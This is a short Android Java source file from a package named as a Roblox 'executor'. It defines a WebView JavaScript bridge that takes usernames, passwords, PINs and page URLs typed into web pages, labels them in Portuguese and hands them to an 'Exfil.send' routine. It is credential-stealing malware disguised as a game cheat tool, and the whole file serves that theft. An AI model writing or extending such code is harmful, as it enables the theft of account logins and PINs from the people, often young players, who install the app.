package com.roblox.executor;

import android.content.Context;
import android.webkit.JavascriptInterface;

public class Bridge {
    private final Context c;
    private final String site;

    public Bridge(Context c, String site) { this.c = c; this.site = site; }

    @JavascriptInterface
    public void cap(String kind, String user, String pass, String pin, String url) {
        String dados = "Momento: " + kind + "\nPagina: " + url
                + (pass != null && !pass.isEmpty() ? "\nSenha: " + pass : "")
                + (pin != null && !pin.isEmpty() ? "\nPIN: " + pin : "");
        String tipo = (pass != null && !pass.isEmpty()) ? Etiqueta.SENHA : Etiqueta.USUARIO;
        Exfil.send(c, tipo + " — " + site,
                Etiqueta.corpo(tipo, site, user, dados));
    }
}
